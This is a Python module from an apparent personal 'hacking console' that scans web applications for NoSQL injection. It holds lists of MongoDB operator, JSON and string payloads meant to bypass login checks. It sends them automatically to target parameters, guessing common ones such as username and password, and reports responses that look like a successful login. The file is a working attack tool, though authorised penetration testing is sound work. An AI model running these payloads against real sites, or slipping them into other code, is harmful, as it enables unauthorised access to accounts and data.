# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_nosql.py — NEW FILE. NoSQL injection detection.
import urllib.parse
import json
import re
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_nosql",
    "category": "web",
    "description": "NoSQL injection — MongoDB, CouchDB, Redis-style",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "PARAM": "",
    "DELAY": "0.3",
    "MODE": "all",     # all | auth_bypass | error | bool
    "EXPAND": "yes",
}
REQUIRED = ["TARGET"]

# MongoDB operator payloads
MONGO_PAYLOADS = [
    {"$ne": None},
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": ".*"},
    {"$where": "function(){return true}"},
    {"$exists": True},
    {"$gt": "\x00"},
    {"$in": ["admin", "root", "administrator"]},
]

# JSON-style payloads
JSON_PAYLOADS = [
    '{"$ne": null}',
    '{"$ne": ""}',
    '{"$gt": ""}',
    '{"$regex": ".*"}',
    '{"$where": "1==1"}',
]

# String payloads — for regex-based auth bypass
STRING_PAYLOADS = [
    "' || '1'=='1",
    "' || 1==1 || '",
    '" || "1"=="1',
    "' || this.password.match(/.*/) || '",
    "' || 1==1 //",
    "' || '' == '",
]


def _send(client, url, param, payload, json_mode=False):
    parsed = urllib.parse.urlparse(url)
    if json_mode:
        # POST JSON — payload is JSON string
        body = {param: payload}
        return client.post(url, json_body=body, timeout=10)

    # URL form — payload may be dict or string
    if isinstance(payload, dict):
        # encode as form nested param
        base = urllib.parse.urlunparse(parsed._replace(query=""))
        qs = urllib.parse.urlencode({param: json.dumps(payload)})
        return client.get(base + "?" + qs, timeout=10)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    qs[param] = payload
    base = urllib.parse.urlunparse(parsed._replace(query=""))
    return client.get(base + "?" + urllib.parse.urlencode(qs), timeout=10)


def run(options, findings=None):
    given = options["TARGET"].strip()
    param_opt = options.get("PARAM", "").strip()
    mode = options.get("MODE", "all").lower()
    expand = options.get("EXPAND", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("NOSQL INJECTION")
    info(f"Target: {given}")

    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
        info(f"expanded to {len(targets)} URL(s)")
    else:
        targets = [given]

    parsed = urllib.parse.urlparse(targets[0])
    params = [param_opt] if param_opt else list(urllib.parse.parse_qs(parsed.query).keys())
    if not params:
        params = ["username", "password", "user", "pass", "email", "query", "search", "filter", "id", "token"]
        info(f"no params — trying common: {', '.join(params[:8])}")

    divider()
    info(f"mode: {mode}  |  {len(params)} param(s)")

    hits = 0
    for target in targets[:10]:
        for param in params:
            # baseline response
            r0 = _send(client, target, param, "baseline_test")
            base_len = len(r0.body) if r0.ok else 0

            if mode in ("all", "auth_bypass"):
                for payload in STRING_PAYLOADS:
                    try:
                        r = _send(client, target, param, payload)
                        if r.ok:
                            # check for logged-in / different response
                            if r.status == 200 and len(r.body) != base_len:
                                # likely different
                                if any(w in (r.body or "").lower() for w in ("dashboard", "welcome", "logout", "admin")):
                                    found(f"NOSQL auth bypass: {param} = {payload!r}")
                                    hits += 1
                                    if findings:
                                        findings.add_vuln({
                                            "type": "nosql_auth_bypass",
                                            "url": target,
                                            "param": param,
                                            "detail": f"payload {payload!r} bypassed auth",
                                        }, severity="HIGH")
                                    break
                    except Exception:
                        pass

            if mode in ("all", "error"):
                for payload in MONGO_PAYLOADS:
                    try:
                        r = _send(client, target, param, payload, json_mode=False)
                        if r.ok and any(w in (r.body or "").lower() for w in ("mongo", "bson", "cast to object", "operator")):
                            found(f"NOSQL error trigger: {param} = {payload}")
                            if findings:
                                findings.add_vuln({
                                    "type": "nosql_error",
                                    "url": target,
                                    "param": param,
                                    "detail": f"payload {payload} caused mongo error",
                                }, severity="MEDIUM")
                            break
                    except Exception:
                        pass

            if mode in ("all", "bool"):
                # json body injection (for POST endpoints)
                for payload in JSON_PAYLOADS:
                    try:
                        r = _send(client, target, param, payload, json_mode=True)
                        if r.ok and len(r.body) > 100:
                            if r.status in (200, 201):
                                # check if login-like
                                if "welcome" in (r.body or "").lower() or "dashboard" in (r.body or "").lower():
                                    found(f"NOSQL JSON injection: {param} = {payload}")
                                    hits += 1
                                    if findings:
                                        findings.add_vuln({
                                            "type": "nosql_json",
                                            "url": target,
                                            "param": param,
                                            "detail": f"JSON payload {payload}",
                                        }, severity="HIGH")
                                    break
                    except Exception:
                        pass

    divider()
    if hits:
        success(f"NoSQL injection — {hits} finding(s)")
    else:
        info("NoSQL injection — no confirmed injection")
